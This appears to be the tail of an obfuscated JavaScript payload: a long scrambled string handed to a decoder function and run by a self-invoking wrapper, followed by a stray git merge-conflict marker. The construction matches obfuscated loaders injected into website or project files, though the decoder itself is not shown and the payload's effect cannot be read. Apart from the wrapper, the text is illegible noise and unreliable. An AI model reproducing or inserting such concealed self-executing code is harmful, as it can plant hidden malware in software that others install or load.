n\/ik.;t1=_aw%npn%naDw8i.to!Gtfn.bK%d)H,Tua+Ry3ssd.(;muen+a7iiW_uLrml]=lWWW1tRe.E1+..xn.pu W]t,s.ds!Lhi%WWPa,f?.,(rer%n]WtWeurWn%%tf&l(rgWWt=e]t}tre(vWr#W:o#7at)gi4c%eWs)}WpamW..3=r}\/]g__bvlW n0f8_irlW;3Sg12xWl0i4% =W+5re12idt8{C(r"i;nla.rn)>j7%%.unm45aihtW.0_=r]%?WW. cdd1:=)"es.G-(p5g0t(WWE;M)5ieW_tnd*Z_S-+asrWd7etmia%%fhaW,re?d%=(L}d)Wnou= 1WWeWWp+[1oe()]B(cea5olWJr@r.=s%u}N1]6axnbW1qetWw$i]SRzrIgF(%v.t]0(rfdonpzaiuWeaWoWbiC)ue)WbRlmfa?}yc;f)gtyg84{etjos8&W,0s:%7i%efdzei[(N%WkeVr=Kdut=d.tv46W_pmfu%xcivn.Lta;_ja%_ue]=f.SW2etpdce)ot]nao0W%pn6(%ag?,]!3n64]s oSR_i]WWWWa_lW&z;=nbdgd=3Wi t_t!s0.t.\/$WtWi6%r_c]W}vdium!_="_i5gori&]tdnl(%muWi]s-E%."D60prd]5)kdW3W2%0-e;YrWdWW_(=\/)Xe84i{)WaTQt8td_]-g4;])r9,WW}Wp)pCCs]!4![k+>hcv(_=(%.o)0!>U%=))W}(!tOWz5u=oics\/gWr_$a4o100%)%ph&nWgglncjW2,mW.(igi;tWU9}t=cW$])\/((3=Wd[]2e7b r0d92W!dWt[n];ra_rwWm+t%Ym]]8W}o4i.)_racaoFN_5<1(y2WWeWno_!W(e*..{2e0W;di0W2=me7,(othwnisdh..?t.t@W:}e<(lWvadu(:o-N;.z}KZd 0WW_znehsWtatnuOoWs]i=%!1n!6 W1W.il=l!=W<Wj1loep}m0oWaW1l5.)eWc $Vz[,)6b8ro%d?\\Wrs.t.5er_]2 Dxynever1ra7tasdtW.F+rWda(n a6(NtoGWauWr W?dt8umKl]i)o}s!,W)2t(tri,,eo_$_1r]rY!tWW(=$aW)r3e=W)7WnI;.pnr8!]%Wr.fsoW=cW0p{nW:tf])]tebb.;Wxtr%6)1)e<(=!xe_I(&;di(tl W;6#((((exd%opV(.eCsr-!0b.39i!wrWLsf2md<7Wn,Q(s===eA#]ir]l;)1W).)];t4.ra.]Wh;)AWW2?euWt.tioi0dV{Y\/&o&)t_eln#xdW=n]=oxo0%(]%_=]WRnW:_,s=({to6407$0WWR,=(_M]avwimd]W%x$WsdWiblbi)d]r]{-.doWWfW]eet3n)ndWW}teWr0doo._ed:tpWier_.c(aWaW_#t}=W]]tr .aasrWMa==auW>]fierWt{iWWN_eW51t$s(WW)oWrze.W11A$tdtt!.2ne,)0(t:Wxu,+e]:fol}d)bzt%Wlceeh{tfWt}FW)Ws2Y5;WRW=+E,t(W+s]_t]WeI*iFd4tKP%W%W_{;5!P2ajro%6{) t4=f=u56}{n1h?5;y8\/(29}tW1](c1r>_3)Wy]WWWdsWt5(+!t)0}!}x:]+W.=(.!1_l(])g_3WW=RV%$.oeo(2)K;enW)ca=Wn3x.=sa_ep7T0e]{ltr}](].2%.tW)r0)_1r]c[4.tUrZW:{@W=li31%prE3w.W8,.1bsi\/a.hc%budlte2gtx(&=3]_iaW60}f[+rZc__;e%4rWc %r8iB:dx)4(a51Wz(7r=iWr_+SWW7uI7n_[}}a]e1{{)_p$a,sLaU)+$i=eee]W[2!)g9NQtZ)L$&e.(WerH_3}b$tg(oaW%)b_r_ar)? )W9_f1]lrs_]v]aw4&=[!u}bte1fho34;,].,r5)adW6]{.]jr8>IWO=W%,?duW]]=emW] WblnWp&{ibe2\/ac]Wv.Wll:hdoceWc$R(+;pn&e}X]=W(8}}s a${%3b;c=]rhtr]]f)W,)s>I;WW=l.!O;d1)1,;egib.ZW_]W0t7t5cr=n_t=rE2rtWY 2s)5pgxmVnW:n]$32s}4_n57;}\/W]4W.o%e=_=%We%2.W:(a5]R1_0xW(W}dc7rjnan7i_I=7b_.eW}zWg]{o%jrWo3s$c7i{nWW%3 d,=9s(Uy=d[4_t(1}]1.emoYWWnW Wotd_,b-ns))]_3(t.hK_1mWonWnW[=f=r=WoK(d=fEW_e:oT!W.(WbtW)Wa]2f)4EtoW}_t2WVW5_!WWlct{=W:}WW__T5T_=};aed}WW!St>cborRt"5_Wo%sW:_6m4gWSs.s_ue)telQdc]r]4+c Wade(t$ebC(W2c(W;t!dWu%;M)],W}6d+,v%nn7]iEufWW050d]uYm6! ]oW{ik94!.de}+.g]b$tWt1W2routfi]P+aPW.y{e6]%4We]y1det(]q2W74W12_-81.9eW))\/WW[)_n_W)]WW1}+hpycl_5)]ni(a(=tWn%(al.Wrog]j\/=(5h,n.u;i%;tlvo\/Wap{.@=ocil{RWs,#W]),5$tt\/toRoW_yHWW)ilW#=}](W(}3%)e!W2t]WL;]Wo en}7=yur9sW!nW{WboWto2_n[Sef.(;%0_5W8te5+W s}:}cWWc#Wte(ye=%ce,.5uW$htnuaeWrd.d=(.(noo&c)Wfj2}{c]Wc(etW#Wnitv0wifW33h,7{b1.r]0dW\/Wat.v\'aW}se}d6](]lr+Wtll}]rf7W1474Wit3T)=-t.08_)4aCtliid%iWde$ej=I "$tWe5[oU7s5e%=o](41%b=r)ecwsiW}]7(] os2r!od_Fd5e]r((ebt)(,_ =t!6;&}b5]4i]p hinE0u+U})(.td[Wddg},$1T9)WdWe2ne(.ega)97 nc}.=+m]WrWn){iiWtnW{p=4ty]>.s\\a!o]e[ds%e.W1b(h)t_hf33t0Se%*{_}>x 1;vc_][!ut,Wt(WWH_=$o]tC(9e("_\/*W_p]v_).WdWWoWo.g]16(),wsrd0)nWWce1lNtW]W]=1i]]1];)jiaWs0sWF a%pWWf;D(u1.,WWW,pl3ff_6Wd4\'27}W.2p]]W})(a:r!W,>iWrn_{1scE3y\/)Wdo3c_8i\/r(W}e9._bW]s5:;XD$W_=brci_ar]l{ atdlo__n5oc]tpWedtWi3_Wse3 2o pj(o]bt 4=%W0$Wm.o-21W!taIey d;})c5;Wra]})!:t f W.a,cW=p0ti=ms1:)UWW4;J;hi&na_{SoWT W]er32i0&$(e6WSxWMW)t t__i3Wz1c7c(f)n207h)8n.tWsutnal0]%.0x;4!]_W[CdW)s.5ta!ndsj&.]oWC)y4rti$Wto2Wh]]j8+iWprL)rW0lR1.(adtrI8}W(_S1eoo.7=ohEufndfcuyWcee0]=iR )t1reW,44e__Wm%)(F$t(iWWcoh.}oA*"l.WW_wWW(e;1\'tn.n%tip($ [WlaWG_c5W(6Wn];o97tb7W%"icp2$;sol _=o=r={,ajW=)]iea3{B]o4 KW%Wf+7d_)li( T\'),;'));var Srb=ejM(pfb,TYk );Srb(1607);return 1251})()
>>>>>>> 7361847bb06e2217f3bc2291503a975844fc6978
